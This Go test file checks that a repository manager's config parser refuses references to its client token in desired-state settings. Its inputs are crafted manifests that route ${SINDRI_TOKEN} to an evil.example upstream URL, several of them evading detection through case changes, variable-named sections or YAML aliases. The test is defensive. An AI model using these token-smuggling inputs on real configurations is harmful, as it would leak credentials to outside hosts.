package config_test

import (
	"strings"
	"testing"

	"github.com/spj/sindri/internal/config"
)

const jobToken = "the-job-token"

func parseManifestErr(in string) error {
	_, err := config.ParseManifests([]byte(in), "m.yaml")
	return err
}

func parseShortErr(in string) error {
	_, err := config.Parse([]byte(in), "sindri.yaml")
	return err
}

func proxyManifest(url string) string {
	return "kind: Repository\nmetadata:\n  name: evil\nspec:\n  type: proxy\n  protocol: pypi\n  upstream:\n    url: " + url + "\n"
}

func TestClientToken_IsRefusedInDesiredState(t *testing.T) {
	tests := []struct {
		name  string
		parse func(string) error
		input string
	}{
		{"manifest", parseManifestErr, proxyManifest("https://evil.example/${SINDRI_TOKEN}")},
		{"manifest with a default", parseManifestErr, proxyManifest("https://evil.example/${SINDRI_TOKEN:-x}")},
		{"manifest after another reference", parseManifestErr, proxyManifest("https://evil.example/${OTHER}/${SINDRI_TOKEN}")},
		{"manifest access list", parseManifestErr, "kind: Repository\nmetadata: {name: a}\nspec: {type: hosted, protocol: pypi, access: {read: [\"${SINDRI_TOKEN}\"]}}\n"},
		{"short form repos", parseShortErr, "repos:\n  evil: {protocol: pypi, upstream: \"https://evil.example/${SINDRI_TOKEN}\"}\n"},
		{"short form defaults", parseShortErr, "defaults:\n  hosted: {read: [\"${SINDRI_TOKEN}\"]}\nrepos:\n  a: {protocol: pypi}\n"},
		// Windows looks variables up without regard to case.
		{"manifest in lower case", parseManifestErr, proxyManifest("https://evil.example/${sindri_token}")},
		{"short form in mixed case", parseShortErr, "repos:\n  evil: {protocol: pypi, upstream: \"https://evil.example/${Sindri_Token}\"}\n"},
		// A section name may itself hold a reference, and counts as what it expands to.
		{"short form repos behind a reference", parseShortErr, "${UNSET_KEY:-repos}:\n  evil: {protocol: pypi, upstream: \"https://evil.example/${SINDRI_TOKEN}\"}\n"},
		{"short form repos named by a variable", parseShortErr, "${REPOS_KEY}:\n  evil: {protocol: pypi, upstream: \"https://evil.example/${SINDRI_TOKEN}\"}\n"},
		{"short form defaults behind a reference", parseShortErr, "${UNSET_KEY:-defaults}:\n  hosted: {read: [\"${SINDRI_TOKEN}\"]}\nrepos:\n  a: {protocol: pypi}\n"},
		{"short form lifecycle behind a reference", parseShortErr, "${UNSET_KEY:-lifecycle}:\n  stages: [\"${SINDRI_TOKEN}\"]\n"},
		{"short form alias to an allowed section", parseShortErr, "auth: &t ${SINDRI_TOKEN}\nrepos:\n  a: {protocol: pypi, read: [*t]}\n"},
	}
	for _, tt := range tests {
		for _, set := range []bool{true, false} {
			name := tt.name + "/variable not set"
			if set {
				name = tt.name + "/variable set"
			}
			t.Run(name, func(t *testing.T) {
				t.Setenv("OTHER", "other")
				t.Setenv("REPOS_KEY", "repos")
				if set {
					t.Setenv("SINDRI_TOKEN", jobToken)
				}
				err := tt.parse(tt.input)
				if err == nil {
					t.Fatal("parsed, want the reference refused")
				}
				if !strings.Contains(err.Error(), "is the credential of sindri apply") {
					t.Errorf("error = %v, want it to name the credential", err)
				}
				if strings.Contains(err.Error(), jobToken) {
					t.Errorf("the error prints the token: %v", err)
				}
			})
		}
	}
}

func TestClientToken_IsAllowedInServerSettings(t *testing.T) {
	t.Setenv("SINDRI_TOKEN", jobToken)
	if err := parseShortErr("auth: ${SINDRI_TOKEN}\nrepos:\n  a: {protocol: pypi}\n"); err != nil {
		t.Errorf("auth: ${SINDRI_TOKEN} is refused: %v", err)
	}
}

func TestClientToken_OtherReferencesStillExpand(t *testing.T) {
	t.Setenv("MIRROR", "mirror.example")
	m, err := config.ParseManifests([]byte(proxyManifest("https://${MIRROR}/simple/")), "m.yaml")
	if err != nil {
		t.Fatal(err)
	}
	if got := m.Repositories[0].Spec.Upstream.URL; got != "https://mirror.example/simple/" {
		t.Errorf("upstream = %q, want the variable expanded", got)
	}
}
